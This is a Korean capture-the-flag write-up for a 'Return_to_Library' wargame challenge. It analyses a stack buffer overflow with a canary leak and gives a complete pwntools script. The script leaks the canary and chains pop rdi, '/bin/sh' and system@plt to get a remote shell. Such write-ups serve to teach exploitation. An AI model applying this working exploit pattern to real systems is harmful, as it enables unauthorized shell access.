---
title: "Return_to_Library"
date: 2026-12-04
summary: "Return_to_Library 문제 풀이"
tags: ["Wargame"]
updated: 2026-12-04
# 이 파일은 Notion 에서 만들어졌습니다. 직접 고치면 다음 동기화에 덮입니다.
# 원본: https://app.notion.com/p/Return_to_Library-42c830f66e3d805c9585e7539b2dcc04
---
# Structure
![main()](5e86a6cbe7.png)
전역 변수로 “/bin/sh” 문자열을 선언 후, main() 함수에서 0x30 크기의 버퍼를 선언하고 system@plt 주소를 바이너리 파일에 넣기 위해 system() 함수를 호출한다.
첫 번째 입력으로 0x30 크기의 버퍼보다 큰 0x100을 read() 함수로 입력 값을 받아 해당 버퍼를 문자열로 출력한다.
두 번째 입력은 릭한 카나리의 주소를 이용하여 다시 0x100 크기의 입력 값을 read() 함수를 통하여 입력한다.
![checksec](d5a52d0506.png)
PIE,Full RELRO를 제외한 보호 기법들이 걸려있다.
# Vuln
해당 문제는 NX가 켜져있어 bof가 발생해 버퍼에 쉘 코드를 입력하고 실행해도 실행되지 않는다.
하지만 system() 함수를 사용하여 system@plt 주소가 있고, “/bin/sh” 문자열이 남아 있으며, 결정적으로 카나리 릭 및 bof가 가능하여 카나리를 릭하고 bof로 system(”/bin/sh”) 호출이 가능하다.
# Exploit
![disass canary](29b01784ad.png)
함수 프롤로그를 보면 지역 변수 공간을 0x40을 할당하고 카나리를 `rbp-0x8` 에 할당하는 것을 알 수 있고,
![disass input buf](e5a50d1ce4.png)
buf는 `rbp-0x40`에 할당하는 것을 알 수 있다, 따라서 buf ↔ 카나리의 차이는 0x38 크기의 차이가 난다.
```python
from pwn import *

# p = process('./rtl')
p = remote(HOST, PORT)

e = ELF('./rtl')
system = p64(e.plt['system'])
binsh = p64(next(e.search(b'/bin/sh')))
pop_rdi_ret = p64(0x400853)
ret = p64(0x400596)

p.sendlineafter(b'Buf: ', b'A'*0x38)
p.recvline()
leaked = (b'\x00' + p.recvn(7))

payload = (b'A'*0x38)+leaked+(b'A'*0x8)+pop_rdi_ret+binsh+ret+system
p.sendline(payload)
p.interactive()
```
따라서 버퍼를 채우는 패딩 값과, 릭한 카나리 값, rbp 패딩, “/bin/sh”을 rdi에 넣는 pop rdi; ret 어셈블리 코드의 주소, “/bin/sh” 문자열 주소, system 호출 시에 16단위 바이트로 패딩을 해야 하기에 현재 8바이트로 나누어 떨어져 16바이트 패딩을 위한 ret 코드 주소와 호출할 system@plt 주소를 페이로드로 만들고, 해당 코드를 실행시키면
![](7ab0c93cf6.png)
플래그를 얻을 수 있다.
# Notes
NX가 켜져 있어 쉘 코드 실행이 되지 않더라도, 라이브러리 함수를 이용하여 bof만 되어도 plt가 있으면 호출이 가능하다.
